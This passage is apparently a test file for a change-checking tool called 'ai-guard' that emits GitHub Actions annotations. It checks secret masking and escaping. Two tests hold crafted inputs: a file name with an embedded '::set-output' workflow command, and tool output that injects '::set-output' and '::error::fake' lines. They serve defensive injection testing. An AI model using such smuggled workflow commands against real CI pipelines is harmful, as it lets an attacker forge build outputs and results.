  it('writes the file and the line of a secret in the annotation, without the secret', async () => {
    const r = repo();
    r.write('src/new.ts', `one\n${GITHUB_TOKEN}\n`);
    const result = await check(r, { format: 'github' });
    expect(result.stdout).toContain('::error file=src/new.ts,line=2,title=secrets/github-token::GitHub token detected (ghp_****)');
    expect(result.stdout).not.toContain(GITHUB_TOKEN);
  });

  it('writes a warning annotation for checks that were not run', async () => {
    const r = repo('checks:\n  on_edit:\n    "*.ts":\n      - tool {file}\n');
    r.write('src/new.ts', `${GITHUB_TOKEN}\n`);
    const result = await check(r, { format: 'github' });
    expect(result.stdout).toContain('::warning title=checks/skipped::checks not run because the change has blocking findings');
  });

  it('writes no annotation and ends with passed when the change passes', async () => {
    const r = repo();
    r.write('src/a.ts', 'changed\n');
    const result = await check(r, { format: 'github' });
    expect(result.exitCode).toBe(0);
    expect(result.stdout).not.toContain('::');
    expect(result.stdout.trimEnd().split('\n').at(-1)).toMatch(/^ai-guard: passed/);
  });

  it('cannot be made to run a workflow command by the name of a file', async () => {
    const r = repo('never_read: ["evil*"]\n');
    r.write('evil,title=x::y\n::set-output name=ok::true.txt', 'x\n');
    const result = await check(r, { format: 'github' });
    expect(result.exitCode).toBe(1);
    const lines = result.stdout.split('\n');
    expect(lines.filter((line) => line.startsWith('::') && !line.startsWith('::error file=evil'))).toEqual([]);
    expect(lines.filter((line) => line.startsWith('::set-output'))).toEqual([]);
    expect(result.stdout).toContain('%0A');
    expect(result.stdout).toContain('%3A%3Aset-output');
  });

  it('indents what a tool printed and escapes it in the annotation, so it cannot start a command either', async () => {
    const r = goRepo();
    r.write('pkg/a.go', 'package pkg\n// edited\n');
    const { run } = fakeRunner((c) => (c.program === 'go' ? { exitCode: 1, stderr: '::set-output name=x::y\n::error::fake' } : {}));
    const result = await checkWith(r, run, { format: 'github' });
    const lines = result.stdout.split('\n');
    expect(lines.filter((line) => line.startsWith('::set-output') || line.startsWith('::error::fake'))).toEqual([]);
    // In the data of an annotation only %, CR and LF are escaped, so what follows the %0A is plain text, not a command.
    expect(result.stdout).toContain('%0A::error::fake');
  });

  it('still reports the errors of usage with exit code 2', async () => {
    const result = await check(repo(), { format: 'github', base: 'nope' });
    expect(result.exitCode).toBe(2);
    expect(result.stderr).toContain('Unknown base ref');
  });
});
